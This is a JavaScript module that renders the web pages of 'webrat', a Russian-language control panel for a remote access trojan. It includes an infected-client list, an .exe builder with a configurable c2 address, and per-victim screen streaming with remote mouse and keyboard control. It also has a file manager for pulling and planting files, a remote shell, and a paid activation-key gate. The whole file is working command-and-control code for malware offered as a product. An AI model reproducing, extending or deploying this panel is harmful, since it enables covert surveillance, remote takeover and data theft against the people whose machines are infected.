'use strict';

const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[c]));

const extra = `
.row:hover{background:#141414}
td a{color:#e8e8e8;text-decoration:none}
.sh{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:10px;font:12px/1.5 "JetBrains Mono",monospace;color:#bbb;min-height:180px;white-space:pre-wrap;word-break:break-all;max-height:52vh;overflow:auto}
.sh-in{display:flex;gap:8px;margin-top:8px}
.sh-in input{flex:1}
.fm-path{display:flex;gap:8px;margin-bottom:10px}
.fm-path input{flex:1}
.shot{max-width:100%;border:1px solid #1e1e1e;border-radius:8px;display:block}
#stage:fullscreen{background:#000;display:flex;align-items:center;justify-content:center}
#stage:fullscreen .shot{max-height:100vh;border:0;border-radius:0}
`;

const head = (title) => `<!doctype html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="color-scheme" content="dark"><title>${esc(title)}</title>
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600&family=JetBrains+Mono:wght@400;500;700&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/style.css"><style>${extra}</style></head>`;

function authPage(mode, error) {
  const reg = mode === 'register';
  return head(reg ? 'регистрация' : 'вход') + `<body><div class="auth">
<form class="card" method="post" action="/api/${reg ? 'register' : 'login'}">
  <div class="auth-logo">webrat</div>
  <div class="auth-sub">${reg ? 'создание аккаунта' : 'вход в панель'}</div>
  ${error ? `<div class="err">${esc(error)}</div>` : ''}
  <label class="fld"><span>логин</span><input name="login" required minlength="3" maxlength="32" autocomplete="username"></label>
  <label class="fld"><span>пароль</span><input name="password" type="password" required minlength="4" autocomplete="${reg ? 'new-password' : 'current-password'}"></label>
  <button class="btn pri wide">${reg ? 'зарегистрироваться' : 'войти'}</button>
  <div class="alt">${reg ? 'есть аккаунт — <a href="/login">войти</a>' : 'нет аккаунта — <a href="/register">создать</a>'}</div>
</form></div></body></html>`;
}

function sidebar(user, active) {
  const item = (key, label, href, count) =>
    `<a class="nav-item${active === key ? ' active' : ''}" href="${href}">${label}${count !== undefined ? `<i>${count}</i>` : ''}</a>`;
  return `<aside><div class="logo">webrat<span>panel v0.3</span></div><nav>
${item('clients', 'клиенты', '/app')}
${item('builder', 'builder', '/app/builder')}
${item('settings', 'настройки', '/app/settings')}
</nav><div class="side-foot">${esc(user.login)}<br>премиум: ${user.premium ? 'активен' : 'нет'}</div></aside>`;
}

function paywall() {
  return `<div class="gate"><form class="card" method="post" action="/api/activate">
<div class="auth-logo">премиум</div>
<div class="auth-sub">панель работает по ключу</div>
<p class="gate-text">Магазин ещё не подключён. Введи ключ активации — доступ откроется сразу.</p>
<label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off" autofocus></label>
<button class="btn pri wide">активировать</button>
<button class="btn wide" type="button" disabled style="margin-top:6px">купить — скоро</button>
</form></div>`;
}

function appPage(user, clients) {
  const online = clients.filter((c) => c.status === 'on').length;

  const rows = clients.map((c) => `<tr class="row">
<td><a href="/app/client/${encodeURIComponent(c.id)}">${esc(c.host)}</a></td>
<td>${esc(c.os)}</td><td>${esc(c.ip)}</td><td>${esc(c.tag || '—')}</td>
<td><span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${c.status === 'on' ? 'online' : 'offline'}</span></td>
<td><button class="mini" onclick="kill('${esc(c.id)}')">убить</button></td></tr>`).join('');

  const body = clients.length
    ? `<table><thead><tr><th>host</th><th>os</th><th>ip</th><th>тег</th><th>статус</th><th></th></tr></thead><tbody>${rows}</tbody></table>`
    : `<div class="empty"><div class="empty-i">0</div><h3>клиентов нет</h3>
<p>Собери exe в разделе builder и запусти на машине — она появится здесь.</p>
<a class="btn" href="/app/builder">открыть builder</a></div>`;

  return head('клиенты') + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><input class="search" placeholder="поиск по host / ip / тегу">
<span class="pill"><i class="dot ${online ? 'on' : ''}"></i>${online} online</span></header>
<div class="content">
<div class="bar"><h2>userlist / ${clients.length}</h2><button class="btn" onclick="location.reload()">обновить</button></div>
${body}</div></main></div>${user.premium ? '' : paywall()}
<script>
async function kill(id) {
  if (!confirm('отключить клиента?')) return;
  await fetch('/api/clients/' + encodeURIComponent(id) + '/kill', { method: 'POST' });
  location.reload();
}
setInterval(async () => {
  const r = await fetch('/api/clients').catch(() => null);
  if (r && r.ok) location.reload();
}, 15000);
</script></body></html>`;
}

function builderPage(user, host) {
  const c2 = `https://${host}`;
  return head('builder') + `<body><div class="app">${sidebar(user, 'builder')}<main>
<header class="top"><span class="pill">сборка .exe</span></header>
<div class="content">
<div class="bar"><h2>builder</h2><button class="btn pri" id="go">собрать</button></div>
<div class="builder">
  <div class="card">
    <h3>параметры сборки</h3>
    <label class="fld"><span>имя сборки</span><input id="name" type="text" value="build_001"></label>
    <label class="fld"><span>тег / группа</span><input id="tag" type="text" value="default"></label>
    <label class="fld"><span>c2 адрес</span><input id="c2" type="text" value="${esc(c2)}"></label>
    <div class="out" style="margin-top:12px">go · windows/amd64 · один файл, зависимостей нет</div>
  </div>
  <div class="card">
    <h3>результат</h3>
    <div class="out" id="out">статус: <b>ожидание</b><br>файл: —<br>размер: —</div>
    <a class="btn pri wide" id="dl" style="margin-top:10px;display:none">скачать exe</a>
  </div>
</div></div></main></div>${user.premium ? '' : paywall()}
<script>
const out = document.getElementById('out');
const clean = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

document.getElementById('go').onclick = async () => {
  out.innerHTML = 'статус: <b>компиляция…</b><br>это занимает до минуты';
  const r = await fetch('/api/build', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      name: document.getElementById('name').value,
      tag: document.getElementById('tag').value,
      c2: document.getElementById('c2').value
    })
  });
  const j = await r.json().catch(() => ({}));
  if (!r.ok) {
    out.innerHTML = 'статус: <b>ошибка</b><br>' + clean(j.error || r.status);
    return;
  }
  out.innerHTML = 'статус: <b>готово</b><br>файл: ' + clean(j.file) + '<br>размер: ' + (j.size / 1048576).toFixed(2) + ' мб';
  const dl = document.getElementById('dl');
  dl.href = j.url;
  dl.style.display = 'block';
};
</script></body></html>`;
}

function settingsPage(user, error, ok) {
  return head('настройки') + `<body><div class="app">${sidebar(user, 'settings')}<main>
<header class="top"><span class="pill">аккаунт</span></header>
<div class="content">
<div class="bar"><h2>подписка</h2></div>
<div class="card" style="max-width:420px">
  <h3>премиум</h3>
  <div class="out">статус: <b>${user.premium ? 'активен' : 'не активирован'}</b></div>
  ${error ? `<div class="err" style="margin-top:10px">${esc(error)}</div>` : ''}
  ${ok ? `<div class="ok" style="margin-top:10px">${esc(ok)}</div>` : ''}
  <form method="post" action="/api/activate" style="margin-top:12px">
    <label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off"></label>
    <button class="btn pri wide">активировать</button>
  </form>
</div>
<div class="bar" style="margin-top:22px"><h2>сессия</h2></div>
<div class="card" style="max-width:420px">
  <h3>${esc(user.login)}</h3>
  <div class="out">роль: <b>${esc(user.role || 'user')}</b></div>
  <form method="post" action="/api/logout" style="margin-top:12px">
    <button class="btn wide">выйти из аккаунта</button>
  </form>
</div>
</div></main></div>${user.premium ? '' : paywall()}</body></html>`;
}

function clientPage(user, c, tab) {
  const tabs = `<div class="tabs">
<a class="tab${tab === 'rd' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}">экран</a>
<a class="tab${tab === 'fm' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}?tab=fm">файлы</a>
<a class="tab${tab === 'sh' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}?tab=sh">shell</a></div>`;

  const rd = `<div class="rd-bar">
<button class="btn pri" id="play">старт</button>
<select id="q"><option value="2">эконом</option><option value="1">нативно</option></select>
<span class="pill" id="fps">0 fps</span>
<button class="btn" id="full">полный экран</button></div>
<div class="rd" id="stage"><img class="shot" id="scr" alt="" style="display:none;cursor:crosshair">
<div class="rd-ph" id="ph">нажми «старт»<br><span>${esc(c.os)} · ${esc(c.ip)}</span></div></div>
<input id="keys" class="search" style="width:100%;margin-top:10px" placeholder="клик по экрану — мышь, правый клик — правый клик, фокус в это поле — клавиатура">`;

  const fm = `<div class="fm-path"><input id="path" value="C:\\Users" placeholder="C:\\"><button class="btn" id="up">вверх</button><button class="btn" id="go">перейти</button></div>
<div class="fm-path"><input id="file" type="file" multiple><button class="btn pri" id="send">загрузить</button></div>
<div id="list" class="out">загрузка…</div>`;

  const sh = `<div class="sh" id="out">готов</div>
<div class="sh-in"><input id="cmd" placeholder="whoami"><button class="btn pri" id="run">выполнить</button></div>`;

  return head(c.host) + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><a class="btn" href="/app">назад</a>
<span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${esc(c.host)}</span>
<span class="pill">${esc(c.user)}</span><span class="pill">${esc(c.ip)}</span><span class="pill">${esc(c.tag || '—')}</span></header>
<div class="content">${tabs}${tab === 'fm' ? fm : tab === 'sh' ? sh : rd}</div></main></div>${user.premium ? '' : paywall()}
<script>
const ID = ${JSON.stringify(c.id)};
const online = ${c.status === 'on'};
const api = (p) => '/api/clients/' + encodeURIComponent(ID) + p;

async function cmd(type, arg, data) {
  if (!online) return { ok: false, data: 'клиент офлайн' };
  const r = await fetch(api('/cmd'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ type, arg, data })
  });
  return r.json().catch(() => ({ ok: false, data: 'ошибка сети' }));
}

async function input(ev) {
  if (!online) return;
  await fetch(api('/input'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(ev)
  }).catch(() => {});
}
${tab === 'rd' ? `
const scr = document.getElementById('scr');
const ph = document.getElementById('ph');
const fpsEl = document.getElementById('fps');
const playBtn = document.getElementById('play');
const keys = document.getElementById('keys');
let live = false, frames = 0, t0 = 0, obj = null;

async function loop() {
  if (!live) return;
  try {
    const r = await fetch(api('/frame') + '?t=' + Date.now(), { cache: 'no-store' });
    if (r.status === 200) {
      const blob = await r.blob();
      if (obj) URL.revokeObjectURL(obj);
      obj = URL.createObjectURL(blob);
      scr.src = obj;
      scr.style.display = 'block';
      ph.style.display = 'none';
      frames++;
    }
  } catch {}
  setTimeout(loop, 120);
}

setInterval(() => {
  const now = performance.now();
  if (t0) fpsEl.textContent = Math.round(frames * 1000 / (now - t0)) + ' fps';
  frames = 0;
  t0 = now;
}, 1000);

playBtn.onclick = async () => {
  live = !live;
  playBtn.textContent = live ? 'стоп' : 'старт';
  playBtn.classList.toggle('pri', !live);
  await fetch(api('/stream'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ on: live, scale: Number(document.getElementById('q').value) })
  }).catch(() => {});
  if (live) { frames = 0; t0 = performance.now(); loop(); }
  else fpsEl.textContent = '0 fps';
};

scr.onclick = (e) => {
  const r = scr.getBoundingClientRect();
  input({ type: 'click', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
  keys.focus();
};

scr.oncontextmenu = (e) => {
  e.preventDefault();
  const r = scr.getBoundingClientRect();
  input({ type: 'rclick', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};

scr.onmousemove = (e) => {
  const r = scr.getBoundingClientRect();
  input({ type: 'move', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};

keys.onkeydown = (e) => {
  e.preventDefault();
  if (e.key.length === 1) input({ type: 'text', text: e.key });
  else input({ type: 'key', key: e.key });
};

document.getElementById('full').onclick = () => {
  if (document.fullscreenElement) document.exitFullscreen();
  else document.getElementById('stage').requestFullscreen();
};

window.addEventListener('beforeunload', () => {
  if (live) navigator.sendBeacon(api('/stream'), new Blob([JSON.stringify({ on: false })], { type: 'application/json' }));
});` : ''}
${tab === 'sh' ? `
const shOut = document.getElementById('out');
const shInput = document.getElementById('cmd');

async function run() {
  const c = shInput.value.trim();
  if (!c) return;
  shOut.textContent += '\\n> ' + c + '\\n';
  shInput.value = '';
  const j = await cmd('shell', c);
  shOut.textContent += (j.data || '') + '\\n';
  shOut.scrollTop = shOut.scrollHeight;
}

document.getElementById('run').onclick = run;
shInput.addEventListener('keydown', (e) => { if (e.key === 'Enter') run(); });` : ''}
${tab === 'fm' ? `
const pathIn = document.getElementById('path');
const list = document.getElementById('list');

function join(base, name) {
  if (name === '..') return base.replace(/[\\\\/][^\\\\/]+$/, '') || 'C:\\\\';
  return base.replace(/[\\\\/]+$/, '') + '/' + name;
}

async function load(p) {
  pathIn.value = p;
  list.textContent = 'загрузка…';
  const r = await fetch(api('/files?path=' + encodeURIComponent(p)));
  const j = await r.json().catch(() => ({ ok: false, error: 'ошибка сети' }));
  if (!j.ok) { list.textContent = j.error || 'не удалось прочитать'; return; }
  list.innerHTML = '';

  const up = document.createElement('div');
  up.className = 'crumb';
  up.innerHTML = '<a href="#">..</a>';
  up.onclick = (e) => { e.preventDefault(); load(join(p, '..')); };
  list.appendChild(up);

  for (const it of j.items) {
    const row = document.createElement('div');
    row.style.cssText = 'display:flex;gap:10px;align-items:center;padding:3px 0';
    const a = document.createElement('a');
    a.href = '#';
    a.textContent = (it.dir ? '[ ] ' : '    ') + it.name;
    a.onclick = (e) => {
      e.preventDefault();
      if (it.dir) load(join(p, it.name));
      else location.href = api('/file?path=' + encodeURIComponent(join(p, it.name)));
    };
    const size = document.createElement('span');
    size.style.cssText = 'color:#666;font-size:11px';
    size.textContent = it.dir ? 'dir' : Math.round(it.size / 1024) + ' kb';
    row.append(a, size);
    list.appendChild(row);
  }
}

document.getElementById('go').onclick = () => load(pathIn.value);
document.getElementById('up').onclick = () => load(join(pathIn.value, '..'));

document.getElementById('send').onclick = async () => {
  for (const f of document.getElementById('file').files) {
    await fetch(api('/file?path=' + encodeURIComponent(join(pathIn.value, f.name))), { method: 'POST', body: f });
  }
  load(pathIn.value);
};

load(pathIn.value);` : ''}
</script></body></html>`;
}

module.exports = { authPage, appPage, builderPage, settingsPage, clientPage };
